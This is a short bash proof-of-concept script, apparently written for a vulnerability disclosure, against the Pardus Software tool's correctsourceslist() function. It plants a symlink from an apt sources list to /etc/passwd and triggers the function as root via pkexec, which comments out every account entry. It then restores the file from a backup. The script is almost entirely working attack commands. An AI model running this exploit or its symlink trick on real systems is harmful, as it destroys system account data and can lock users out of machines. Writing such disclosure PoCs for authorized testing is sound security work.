#!/usr/bin/env bash
# =============================================================
#  PoC: correctsourceslist() writes through a symlink and
#  corrupts /etc/passwd.
#
#  FOR AUTHORIZED TESTING ONLY, on a disposable Pardus VM.
#  This WILL comment out every line of /etc/passwd — snapshot
#  first, and be ready to restore from /etc/passwd- backup.
# =============================================================
SYSACTIONS=/usr/share/pardus/pardus-software/src/SysActions.py

echo "[1] Back up /etc/passwd"
sudo cp -a /etc/passwd /root/passwd.poc-backup

echo "[2] Plant a symlink in sources.list.d -> /etc/passwd"
sudo ln -sf /etc/passwd /etc/apt/sources.list.d/test_poc.list

echo "[3] Trigger the vulnerable function as root"
pkexec "$SYSACTIONS" fixapt

echo "[4] Observe the damage"
head -5 /etc/passwd
echo "    (every line now starts with '#')"

echo "[5] Restore"
sudo rm -f /etc/apt/sources.list.d/test_poc.list
sudo cp -a /root/passwd.poc-backup /etc/passwd
echo "Done and restored."
